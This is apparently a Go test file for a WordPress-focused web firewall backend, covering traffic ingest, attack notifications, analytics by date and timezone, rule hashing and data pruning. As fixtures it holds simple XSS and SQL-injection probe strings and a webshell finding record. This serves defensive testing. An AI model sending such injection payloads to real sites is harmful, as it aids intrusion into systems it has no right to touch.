	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	bundle, err := store.CreateAgent(CreateAgentParams{Name: "wp-prod", Mode: "auto", WatchPaths: []string{"/var/www/wp"}})
	if err != nil {
		t.Fatal(err)
	}

	payload := `[{"source_ip":"203.0.113.88","method":"POST","path":"/wp-comments-post.php","category":"xss","severity":"medium","action":"blocked","rule_id":"rule_builtin_xss","rule_name":"XSS Script, Event & URI Injection","status_code":403}]`
	req, _ := http.NewRequest(http.MethodPost, ts.URL+"/api/agent/traffic", strings.NewReader(payload))
	req.Header.Set("Authorization", "Bearer "+bundle.AgentToken)
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on traffic ingest, got %d", resp.StatusCode)
	}

	notifs, err := store.ListNotifications(10)
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, n := range notifs {
		if n.Type == "attack" && strings.Contains(n.Title, "XSS") {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected attack notification for medium-severity blocked XSS, got %+v", notifs)
	}
}

func TestAnalyticsTimeSeriesParsesGoTimestampsAndDateRange(t *testing.T) {
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "analytics.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	bundle, err := store.CreateAgent(CreateAgentParams{Name: "wp-blog", Mode: "auto", WatchPaths: []string{"/var/www/html"}})
	if err != nil {
		t.Fatal(err)
	}

	now := time.Now().UTC()
	yesterday := now.Add(-24 * time.Hour)
	err = store.SaveTrafficEvent(shared.TrafficEvent{
		AgentID:   bundle.Agent.ID,
		SourceIP:  "203.0.113.10",
		Method:    "POST",
		Path:      "/wp-comments-post.php",
		Query:     "",
		BodySample: "comment=<script>alert(1)</script>",
		Category:  "xss",
		Severity:  "high",
		Action:    "blocked",
		RuleID:    "rule_builtin_xss",
		RuleName:  "XSS Script, Event & URI Injection",
		StatusCode: 403,
		CreatedAt: now,
	})
	if err != nil {
		t.Fatal(err)
	}
	err = store.SaveTrafficEvent(shared.TrafficEvent{
		AgentID:   bundle.Agent.ID,
		SourceIP:  "203.0.113.11",
		Method:    "GET",
		Path:      "/",
		Query:     "id=1 UNION SELECT 1,2,3--",
		Category:  "sqli",
		Severity:  "critical",
		Action:    "blocked",
		RuleID:    "rule_builtin_sqli",
		RuleName:  "SQL Injection Core",
		StatusCode: 403,
		CreatedAt: yesterday,
	})
	if err != nil {
		t.Fatal(err)
	}

	res, err := store.GetAnalytics(AnalyticsQuery{
		Granularity: "day",
		AgentID:     bundle.Agent.ID,
		TZOffsetMin: -420,
	})
	if err != nil {
		t.Fatal(err)
	}
	if res.KPI.TotalBlocked != 2 {
		t.Fatalf("expected TotalBlocked=2, got %d", res.KPI.TotalBlocked)
	}
	sumBlocked := 0
	for _, b := range res.TimeSeries {
		sumBlocked += b.Blocked
	}
	if sumBlocked != 2 {
		t.Fatalf("expected TimeSeries sum of Blocked=2 (non-zero spikes), got %d (%+v)", sumBlocked, res.TimeSeries)
	}

	// Custom From/To single-day range (today local WIB) should match only today's XSS event
	loc := clientLocation(-420)
	todayStr := now.In(loc).Format("2006-01-02")
	filtered, err := store.ListTrafficEventsFiltered(TrafficFilter{
		AgentID:     bundle.Agent.ID,
		From:        todayStr,
		To:          todayStr,
		TZOffsetMin: -420,
		Limit:       50,
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(filtered) != 1 || filtered[0].Category != "xss" {
		t.Fatalf("expected 1 today XSS event for custom date filter %s, got %+v", todayStr, filtered)
	}
}

func TestRulesHashStableAcrossHitCountUpdates(t *testing.T) {
	store, err := NewStore(filepath.Join(t.TempDir(), "hash.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	bundle, err := store.CreateAgent(CreateAgentParams{Name: "hash-test", Mode: "auto"})
	if err != nil {
		t.Fatal(err)
	}
	h1, _, _, err := store.RulesHashForAgent(bundle.Agent.ID)
	if err != nil {
		t.Fatal(err)
	}

	if err := store.SaveTrafficEvent(shared.TrafficEvent{
		AgentID:    bundle.Agent.ID,
		SourceIP:   "203.0.113.5",
		Method:     "GET",
		Path:       "/",
		Query:      "s=maxwin",
		Category:   "judol",
		Severity:   "medium",
		Action:     "blocked",
		RuleID:     "rule_builtin_judol_spam",
		RuleName:   "Online Gambling (Judol / Judi Bola) Spam Injection",
		StatusCode: 403,
		CreatedAt:  time.Now().UTC(),
	}); err != nil {
		t.Fatal(err)
	}

	h2, rules2, _, err := store.RulesHashForAgent(bundle.Agent.ID)
	if err != nil {
		t.Fatal(err)
	}
	if h1 != h2 {
		t.Fatalf("expected RulesHash to stay stable when only hit_count increments: before=%s after=%s", h1, h2)
	}
	var hitUpdated bool
	for _, r := range rules2 {
		if r.ID == "rule_builtin_judol_spam" && r.HitCount == 1 {
			hitUpdated = true
		}
	}
	if !hitUpdated {
		t.Fatalf("expected hit_count=1 to be persisted in DB while hash stayed stable")
	}
}

func TestStorePruneOldDataRetentionAndAuditChain(t *testing.T) {
	store, err := NewStore(filepath.Join(t.TempDir(), "prune.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	bundle, err := store.CreateAgent(CreateAgentParams{Name: "prune-test", Mode: "auto"})
	if err != nil {
		t.Fatal(err)
	}
	agID := bundle.Agent.ID
	now := time.Now().UTC()
	oldTime := now.AddDate(0, 0, -45)

	// 1. Insert 1 aged traffic event + 4 recent events (cap = 2)
	for i, ts := range []time.Time{oldTime, now.Add(-3 * time.Minute), now.Add(-2 * time.Minute), now.Add(-1 * time.Minute), now} {
		if err := store.SaveTrafficEvent(shared.TrafficEvent{
			ID:        fmt.Sprintf("trf_%d", i),
			AgentID:   agID,
			SourceIP:  "203.0.113.9",
			Method:    "GET",
			Path:      "/",
			Category:  "xss",
			Severity:  "high",
			Action:    "blocked",
			CreatedAt: ts,
		}); err != nil {
			t.Fatal(err)
		}
	}

	// 2. Insert 1 aged open finding (must survive) and 1 aged resolved finding (must be pruned)
	if _, _, err := store.SaveFindingWithOutcome(shared.Finding{
		ID:          "fnd_open_old",
		AgentID:     agID,
		Category:    "webshell",
		Severity:    "critical",
		FilePath:    "/var/www/shell.php",
		FileHash:    "h1",
		RuleMatched: "eval_post",
		Status:      "open",
		DetectedAt:  oldTime,
	}); err != nil {
		t.Fatal(err)
	}
	if _, _, err := store.SaveFindingWithOutcome(shared.Finding{
		ID:          "fnd_resolved_old",
		AgentID:     agID,
		Category:    "judol",
		Severity:    "medium",
		FilePath:    "/var/www/old.php",
		FileHash:    "h2",
		RuleMatched: "gacor",
		Status:      "resolved",
		DetectedAt:  oldTime,
	}); err != nil {
		t.Fatal(err)
	}

	// 3. Aged incident, notification, ai_usage, plus audit log
	if err := store.SaveBypassIncident(shared.BypassIncident{
		ID: "inc_old", AgentID: agID, TriggerType: "xss", SourceIP: "1.2.3.4", Method: "GET", Path: "/", DetectedAt: oldTime,
	}, "summary", "", "local"); err != nil {
		t.Fatal(err)
	}
	if err := store.SaveNotification(shared.NotificationEvent{
		ID: "ntf_old", Type: "traffic", Severity: "high", AgentID: agID, Title: "old", Message: "old", CreatedAt: oldTime,
	}); err != nil {
		t.Fatal(err)
	}
	if _, err := store.db.Exec(`INSERT INTO ai_usage(day, calls) VALUES (?, ?)`, oldTime.Format("2006-01-02"), 5); err != nil {
		t.Fatal(err)
	}
	store.RecordAudit("admin", "test_prune", agID, "retention check")

	stats, err := store.PruneOldData(RetentionPolicy{
		TrafficMaxAgeDays:   14,
		TrafficMaxRows:      2,
		FindingsMaxAgeDays:  30,
		FindingsMaxRows:     100,
		IncidentsMaxAgeDays: 30,
		IncidentsMaxRows:    100,
		NotifsMaxAgeDays:    14,
		NotifsMaxRows:       100,
		AIUsageMaxAgeDays:   30,
	})
	if err != nil {
		t.Fatalf("PruneOldData failed: %v", err)
	}
	if stats.TrafficDeleted != 3 {
		t.Fatalf("expected 3 traffic rows deleted (1 aged + 2 over cap), got %d", stats.TrafficDeleted)
	}
	if stats.FindingsDeleted != 1 || stats.IncidentsDeleted != 1 || stats.NotifsDeleted != 1 || stats.AIUsageDeleted != 1 {
		t.Fatalf("unexpected prune counts: %+v", stats)
	}

	remTraffic, err := store.ListTrafficEvents(agID, "", "", 50)
	if err != nil || len(remTraffic) != 2 {
		t.Fatalf("expected 2 newest traffic events remaining, got %d (err=%v)", len(remTraffic), err)
	}
	remFindings, err := store.ListFindings(agID, "", "", 50)
	if err != nil || len(remFindings) != 1 || remFindings[0].ID != "fnd_open_old" {
		t.Fatalf("expected aged open finding to survive pruning, got %+v (err=%v)", remFindings, err)
	}
	audits, chainValid, err := store.ListAuditLogs(20)
	if err != nil || !chainValid || len(audits) == 0 {
		t.Fatalf("expected valid audit chain after pruning, valid=%v len=%d err=%v", chainValid, len(audits), err)
	}
}
